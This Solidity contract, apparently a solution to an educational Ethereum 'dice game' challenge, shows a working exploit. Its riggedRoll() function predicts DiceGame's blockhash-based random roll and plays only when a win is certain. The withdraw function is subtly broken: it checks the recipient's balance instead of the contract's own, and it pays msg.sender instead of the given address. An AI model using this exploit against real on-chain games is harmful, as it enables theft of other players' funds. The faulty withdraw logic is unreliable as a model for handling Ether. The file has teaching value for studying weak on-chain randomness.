pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    error WrongNumber();

    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Implement the `withdraw` function to transfer Ether from the rigged contract to a specified address.
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 riggedRollBalance = address(_addr).balance;
        require(riggedRollBalance > 0, "No founds to withdraw, win the game first!");

        (bool sent, ) = msg.sender.call{value: _amount}("Value on your wallet!");
        require(sent, "Failed to send ETH");
    }

    // Create the `riggedRoll()` function to predict the randomness in the DiceGame contract and only initiate a roll when it guarantees a win.
    function riggedRoll() public {
        require(address(this).balance >= 0.002 ether, "Not enough balance");

        // Predicting the roll value based on hash
        bytes32 prevHash = blockhash(block.number - 1);
        uint256 currentNonce = diceGame.nonce();
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), currentNonce));
        uint256 roll = uint256(hash) % 16;

        console.log("\t", "   Roll predicted:", roll);

        // Only call rollTheDice() on winning conditions
        if (roll <= 5) {
            diceGame.rollTheDice{value: 0.002 ether}();
        } else {
            revert WrongNumber();
        }
    }

    // Include the `receive()` function to enable the contract to receive incoming Ether.
    receive() external payable {

}
}
